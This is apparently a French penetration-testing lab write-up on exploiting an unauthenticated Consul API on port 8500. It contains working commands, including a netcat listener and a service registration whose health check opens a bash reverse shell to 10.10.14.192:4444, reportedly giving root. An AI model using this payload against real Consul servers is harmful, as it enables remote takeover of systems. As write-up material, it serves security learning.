---
icon: server
---

# Consul - 8500

### Découverte du Port 8500 (Consul)

En observant les ports ouverts, nous avons repéré le port **8500**, qui correspond à l'interface web de Consul.

<figure><img src="../.gitbook/assets/image (2973).png" alt=""><figcaption></figcaption></figure>

Après avoir effectué une requête sur `127.0.0.1:8500/ui/`, nous avons trouvé la version de Consul **1.19.2**.

```bash
curl 127.0.0.1:8500/ui/
```

<figure><img src="../.gitbook/assets/image (2974).png" alt=""><figcaption></figcaption></figure>

#### Vérification de l'Accès à l'API REST

Nous avons testé l'API REST de Consul pour vérifier si elle était accessible sans authentification :

```bash
curl http://127.0.0.1:8500/v1/agent/self
```

Nous avons obtenu une réponse confirmant que l'API était ouverte.

### Exploitation via une Check Malveillante

{% embed url="https://www.exploit-db.com/exploits/51117" %}

Nous avons enregistré un service avec une check malveillante en utilisant une commande bash pour ouvrir un reverse shell vers notre machine :

```bash
nc -lvnp 4444
```

#### Enregistrement d’un service avec une check malveillante

Consul permet d’enregistrer dynamiquement des services via une requête HTTP. On exploite cela pour créer une "check" qui exécute une commande bash.

```bash
curl -X PUT http://127.0.0.1:8500/v1/agent/service/register -d '{
  "Name": "pwned",
  "ID": "pwned",
  "Check": {
    "Args": ["/bin/bash", "-c", "bash -i >& /dev/tcp/10.10.14.192/4444 0>&1"],
    "Interval": "10s"
  }
}'
```

Ce que fait ce payload :

* `Check.Args[]` : contient une commande bash qui ouvre un **reverse shell**.
* `Interval`: définit une exécution automatique toutes les 10 secondes.

En exécutant ce payload, nous avons réussi à obtenir un shell root.

<figure><img src="../.gitbook/assets/{ECA0A6E5-FC3C-4FE7-BFB8-AF9E5F0EEC6F}.png" alt=""><figcaption></figcaption></figure>
